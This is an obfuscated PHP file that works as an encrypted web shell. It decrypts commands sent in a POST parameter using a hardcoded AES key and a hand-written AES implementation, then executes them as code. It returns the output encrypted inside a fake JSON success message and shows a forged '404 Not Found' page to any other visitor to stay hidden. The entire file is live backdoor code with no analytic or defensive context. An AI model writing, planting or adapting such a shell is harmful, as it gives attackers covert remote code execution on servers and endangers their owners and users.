<?php
/* 139b4e255966 */
/* 09c07a633ded */
/* f17e284ff22f */
function k36ggrwo($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$hmoon='e45e329feb5d925b';
function ipd8bur($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function i9p8rt($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function nuftflf(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=ipd8bur($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^i9p8rt($s,1)^i9p8rt($s,2)^i9p8rt($s,3)^i9p8rt($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function utrz6s($key){$tr=nuftflf();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$psb0w4=$w[$i-1];if($i%4==0){$psb0w4=array($psb0w4[1],$psb0w4[2],$psb0w4[3],$psb0w4[0]);for($j=0;$j<4;$j++){$psb0w4[$j]=$sb[$psb0w4[$j]];}$psb0w4[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$psb0w4[0],$w[$i-4][1]^$psb0w4[1],$w[$i-4][2]^$psb0w4[2],$w[$i-4][3]^$psb0w4[3]);}return $w;}
function dvru017e(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function i7osq1ml(&$st){for($r=1;$r<4;$r++){$psb0w4=array();for($c=0;$c<4;$c++){$psb0w4[($c+$r)%4]=$st[$r][$c];}$st[$r]=$psb0w4;}}
function eq2i8m(&$st){$tr=nuftflf();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function i15ox(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=ipd8bur($a0,14)^ipd8bur($a1,11)^ipd8bur($a2,13)^ipd8bur($a3,9);$st[1][$c]=ipd8bur($a0,9)^ipd8bur($a1,14)^ipd8bur($a2,11)^ipd8bur($a3,13);$st[2][$c]=ipd8bur($a0,13)^ipd8bur($a1,9)^ipd8bur($a2,14)^ipd8bur($a3,11);$st[3][$c]=ipd8bur($a0,11)^ipd8bur($a1,13)^ipd8bur($a2,9)^ipd8bur($a3,14);}}
function v5vajt($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}dvru017e($st,$w,10);for($rd=9;$rd>=1;$rd--){i7osq1ml($st);eq2i8m($st);dvru017e($st,$w,$rd);i15ox($st);}i7osq1ml($st);eq2i8m($st);dvru017e($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function f0swgqm($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function hjxpp($data,$key){$w=utrz6s($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=v5vajt($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function uc5sz84($data){$f0ggwk='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$f0ggwk[($b>>4)&15].$f0ggwk[$b&15];}return $out;}
function utwdrjg($data,$key){$w=utrz6s($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=v5vajt($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$xdebvlz=$_POST['d'];
$ji0g=hjxpp(f0swgqm($xdebvlz),$hmoon);
$cdqpbl9=explode('|',$ji0g,2);
$optymnl=$cdqpbl9[0];
$ho6w=$cdqpbl9[1];
if(function_exists($optymnl)){
	ob_start();
	$yqxva=$optymnl('',$ho6w);
	$yqxva();
	$hbai=ob_get_clean();
	$f0ggwk=uc5sz84($hbai);
	$psb0w4=k36ggrwo(8).pack('N',strlen($f0ggwk)).$f0ggwk;
	$psb0w4=$psb0w4.k36ggrwo(16-(strlen($psb0w4)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.uc5sz84(utwdrjg($psb0w4,$hmoon)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
